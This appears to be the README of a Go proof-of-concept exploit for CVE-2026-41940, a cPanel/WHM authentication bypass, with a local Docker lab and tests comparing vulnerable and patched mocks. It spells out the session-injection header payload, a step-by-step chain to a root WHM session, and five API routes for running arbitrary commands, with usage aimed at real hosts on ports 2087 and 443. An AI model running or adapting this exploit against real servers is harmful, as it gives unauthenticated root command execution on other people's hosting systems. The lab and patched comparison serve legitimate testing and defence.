# CVE-2026-41940 - cp41940

> ## Disclaimer
>
> **FOR AUTHORIZED TESTING ONLY!**
>
> **For educational purposes and authorized security testing only.** Use these
> materials only against systems you own or have explicit written permission to
> test. Unauthorized access, disruption, and any unlawful use are prohibited; the
> author does not endorse such actions and accepts no liability for damage
> resulting from use of these materials. Everything is provided "as is", without
> warranties. By using this repository you accept full responsibility for your
> actions and compliance with applicable law.
>
> The lab runs locally only and binds to `127.0.0.1`; do not expose it to
> untrusted networks.

Single-file Go proof-of-concept for CVE-2026-41940, a cPanel/WHM
authentication bypass. It works on one target per invocation and uses only
the standard library.

- **check** (default) - injects `expired=1` into a pre-auth session and looks
  for the `msg_code:[expired_session]` marker.
- **exploit** - obtains a root WHM session through the same primitive.
- **exploit -cmd** - confirms root access and runs one command on the target.

This repository contains the PoC, a Docker Compose lab with both the
vulnerable and patched behaviour, and end-to-end tests proving the exploit
works on the vulnerable lab and fails on the patched one.

## Requirements

- Docker with Docker Compose
- Go 1.22+ (standard library only, no third-party modules)
- Python 3.8+ for the test suite (standard library only)
- Internet access on first run to pull the `golang:1.27-alpine` and
  `alpine:3.20` base images

## Quick start

```bash
docker compose up -d --build
go build -o cp41940 .
./cp41940 check   -t 127.0.0.1:18087 -s http -no-alt-ports
./cp41940 exploit -t 127.0.0.1:18087 -s http -no-alt-ports
./cp41940 exploit -t 127.0.0.1:18087 -s http -no-alt-ports -cmd "id; hostname"
```

On Windows use `cp41940.exe` and PowerShell; the arguments are identical.
`-s http` is required because the lab speaks plain HTTP on port `18087`
(with `-s auto` a non-standard port defaults to `https`), and `-no-alt-ports`
keeps the probe to the lab port instead of also dialling 2087/2086/443.

### Running services

| Service | Build | Local URL | Role |
|---|---|---|---|
| `vuln` | `./lab` | `http://127.0.0.1:18087` | Mock cPanel/WHM that merges the crafted `Authorization: Basic` fields into the pre-auth session |
| `patched` | `./lab` | `http://127.0.0.1:18088` | Same mock with the fixed session parser: the crafted header is rejected with HTTP 401 |

How the lab is built:

- `lab/mockwhm.go` is a behavioural emulation of the cPanel/WHM login and
  session flow the PoC drives: `/login` mints a `whostmgrsession=<base>,<sig>`
  cookie; `Authorization: Basic` carrying `\xff\nexpired=1` (check primitive)
  or the root payload with `hasroot=1` (exploit primitive) merges those
  fields into the pre-auth session and answers `302 Location: /cpsess##########/`;
  the token path then serves the expired-session marker or the WHM API
  (`/json-api/version`, `listaccts`, `applist`, `cpanel` module `Exec`).
- The proxy subdomain prefixes `/___proxy_subdomain_whm` and
  `/___proxy_subdomain_cpanel` are accepted and preserved in redirects, like
  the real reverse-proxy front end on port 443.
- In `vuln` mode the WHM `Exec` API runs the command with `sh -c` inside the
  mock container, standing in for the root WHM session.
- In `patched` mode the crafted `Authorization` header is rejected with 401
  before it can touch the session; the normal login flow still works, so the
  false-negative path (pre-auth cookie minted, no `cpsess` token) matches the
  patched behaviour.

CVE-2026-41940 is the pre-auth session field injection in cPanel/WHM that
lets an unauthenticated request promote a pre-auth session to an authenticated
root WHM session. cPanel released the fix in its 2026-12 security update; the
lab's `patched` service models the fixed session parser, not the full cPanel
codebase.

### Vulnerable lab (`:18087`)

```text
[*] check mode  target=127.0.0.1:18087  timeout=15s  retries=2
[+] 127.0.0.1:18087          VULNERABLE surface=whm-proxy@18087

[*] exploit mode  target=127.0.0.1:18087  timeout=15s  retries=2
[+] 127.0.0.1:18087          EXPLOITED surface=direct@18087 version=11.134.0.10 token=/cpsess1234567890
      cmd id; hostname
      uid=0(root) gid=0(root) groups=0(root)
      lab-whm
```

### Patched lab (`:18088`)

Same commands with port `18088`:

```bash
./cp41940 check   -t 127.0.0.1:18088 -s http -no-alt-ports
./cp41940 exploit -t 127.0.0.1:18088 -s http -no-alt-ports -cmd "id"
```

Expected output:

```text
[-] 127.0.0.1:18088          NOT_VULNERABLE
```

and for `exploit`:

```text
[-] 127.0.0.1:18088          NOT_VULNERABLE detail=no session cookie or cpsess token
```

## Tests on both labs

`tests/test_versions.py` starts the compose lab, waits for both containers,
builds the PoC, and checks:

| Test | Expected |
|---|---|
| `check` on `:18087` | `VULNERABLE`, surface contains `whm-proxy` |
| `exploit` on `:18087` | `EXPLOITED`, version `11.134.0.10`, token starts `/cpsess` |
| `exploit -cmd "id; hostname"` on `:18087` | `EXPLOITED`, output contains `uid=0(root)` |
| `check` on `:18088` | `NOT_VULNERABLE` |
| `exploit -cmd "id"` on `:18088` | `NOT_VULNERABLE` |

```powershell
python -m unittest tests.test_versions -v
```

```bash
python3 -m unittest tests.test_versions -v
```

The suite leaves the containers running for manual inspection.

## Manual verification

```bash
# Both labs mint a pre-auth whostmgrsession cookie on /login
curl -s -i http://127.0.0.1:18087/login | grep -i set-cookie
curl -s -i http://127.0.0.1:18088/login | grep -i set-cookie
```

The session cookie itself is normal on both. The difference is what happens
when the crafted `Authorization: Basic` header carrying `\xff\nexpired=1` is
sent with that cookie: the vulnerable lab answers `302` with a `/cpsess...`
token (and the token path returns `msg_code:[expired_session]`), the patched
lab answers `401`. The PoC does this in one shot:

```bash
./cp41940 check -t 127.0.0.1:18087 -s http -no-alt-ports
./cp41940 check -t 127.0.0.1:18088 -s http -no-alt-ports
```

## Usage

```text
cp41940 check   [options] -t TARGET
cp41940 exploit [options] -t TARGET [-cmd CMD]
cp41940 [options] -t TARGET
```

`-t` / `-target` accepts one target per invocation:

```text
192.0.2.10:2087
192.0.2.10
host.example.com:2087
https://whm.example.com:2087
[2001:db8::1]:2087
```

Defaults:

- Port `2087`; for hostnames starting with `whm.`, `cpanel.`, `webmail.` or
  `webdisk.` the default port is `443`.
- Scheme `auto` picks `http` for ports `80`, `2080`, `2082`, `2086`, `2095`
  and `https` for all other ports. `-s http` or `-s https` forces one scheme.

## Options

| Option | Default | Description |
|---|---|---|
| `-t`, `-target` | - | Single target: IP, IP:PORT, host:port, URL or [IPv6]:port |
| `-p`, `-port` | `2087` | Default port for targets without an explicit port |
| `-s`, `-scheme` | `auto` | `auto`, `http`, `https` |
| `-timeout` | `15` | Per-request timeout, seconds |
| `-retries` | `2` | Attempts on network error, `1..10` |
| `-hostname` | auto-discovered | Override the canonical Host header |
| `-users` | built-in list | cPanel usernames for the cPanel check surface |
| `-no-alt-ports` | off | Probe only the target port (skip WHM 2087/2086 and proxy paths on 443) |
| `-no-color` | off | Disable ANSI colors (also honors `NO_COLOR`) |
| `-o`, `-output` | - | Write the result to a readable text file |
| `-cmd` | - | Exploit: run one command after root access is confirmed |

## Check mode

The check injects `expired=1` into the `Authorization: Basic` value with the
session name taken from the login cookie, then requests the resulting `cpsess`
token path and looks for `msg_code:[expired_session]` in the response. No
passwords are guessed.

Probed surfaces:

- WHM on ports `2087` and `2086` with a random username.
- Proxy paths `/___proxy_subdomain_whm` and `/___proxy_subdomain_cpanel` on
  port `443`.
- The target port when it is not one of the above.
- For targets on ports `2082`/`2083`, the cPanel surface using usernames from
  `-users`.

Alternate ports are pre-checked with a TCP connection attempt (2-second
timeout). Username list probes run with bounded parallelism. The canonical
host is discovered via `GET /openid_connect/cpanelid` by parsing the
`Location` header; the target host is used as a fallback. `-hostname` takes
precedence.

| Status | Meaning |
|---|---|
| `VULNERABLE` | Session injection is confirmed |
| `NOT_VULNERABLE` | Target is reachable; vulnerability is not confirmed |
| `ERROR` | Target is unreachable; TLS, network or timeout error |

## Exploit mode

Exploitation chain:

1. Obtain a pre-auth session via `/login/?login_only=1` (or alternative login
   endpoints).
2. Inject root fields via `Authorization: Basic` and the `Cookie` header
   containing the session.
3. Extract the `cpsess` token from the `Location` header.
4. Request `/scripts2/listaccts` to flush the session into the daemon cache.
5. Verify root access via `/json-api/version`, `/json-api/listaccts`,
   `/json-api/applist` and `/scripts2/listaccts`.

With `-cmd`, the command is attempted through the WHM JSON API methods:

1. `json-api/cpanel`, module `Exec`, function `exec`.
2. `json-api/cpanel` with `cpanel_jsonapi_user=root`.
3. `/execute/Exec/exec`.
4. WHM API `scripts/run_script`.
5. WHM API `rawexec`.

| Status | Meaning |
|---|---|
| `EXPLOITED` | WHM root access is confirmed; the command (if any) returned output |
| `PARTIAL` | Root access is confirmed but the command failed, or the token leaked without root confirmation |
| `NOT_VULNERABLE` | Root access is not confirmed |
| `ERROR` | Target is unreachable or no response |

## Output

Console output has one result line, the command output in exploit mode, and a
summary. `-o FILE` writes the same result as readable text:

```text
target:         192.0.2.10:2087
status:         EXPLOITED
canonical:      192.0.2.10
surface:        whm@2087
version:        11.136.0.4
token:          /cpsess1234567890
session:        abc123
command:        id
command_output:
  uid=0(root) gid=0(root) groups=0(root)
elapsed_ms:     812
```

Exit codes: `0` - run completed or help printed; `2` - invalid arguments,
bad target, or output file error.

## Notes and limitations

- One target per invocation.
- TLS certificate verification is disabled; TLS 1.0+ and legacy cipher suites
  are supported.
- The lab is a behavioural mock, not cPanel itself: it implements the login,
  session, token and WHM API endpoints the PoC uses. The `patched` service
  models the fixed session parser.
- The cPanel surface check on ports `2082`/`2083` requires an existing
  username; if none of the supplied usernames exists, a false negative is
  possible. WHM ports `2087`/`2086` and proxy paths on `443` are also checked
  for such targets.
- On servers with a missing or expired cPanel license, most WHM API functions
  return `Cannot Read License File`; the web interface may return
  `503 cPanel License Activation`.
- Session tokens have a limited lifetime.
- `-cmd` runs one command per invocation through the WHM API methods above;
  it does not create temporary accounts or write files to the target.
- Only IPv4/URL/IPv6 single targets are accepted.

## Cleanup

```bash
docker compose down -v --remove-orphans
```

Removes both containers and the compose network. Images stay cached until
removed manually:

```bash
docker image rm cp-41940-vuln cp-41940-patched
```

## Files

```text
CP-41940/
  README.md
  LICENSE                   # MIT
  go.mod
  main.go                   # PoC: check / exploit / -cmd
  docker-compose.yml        # vuln (:18087) + patched (:18088)
  lab/
    Dockerfile              # Go WHM mock
    mockwhm.go              # cPanel/WHM login + session emulation
  tests/
    test_versions.py        # vulnerable vs patched end-to-end tests
```

## License

MIT - see [LICENSE](LICENSE).

## References

- CVE: https://nvd.nist.gov/vuln/detail/CVE-2026-41940
- cPanel security releases: https://docs.cpanel.net/release-notes/
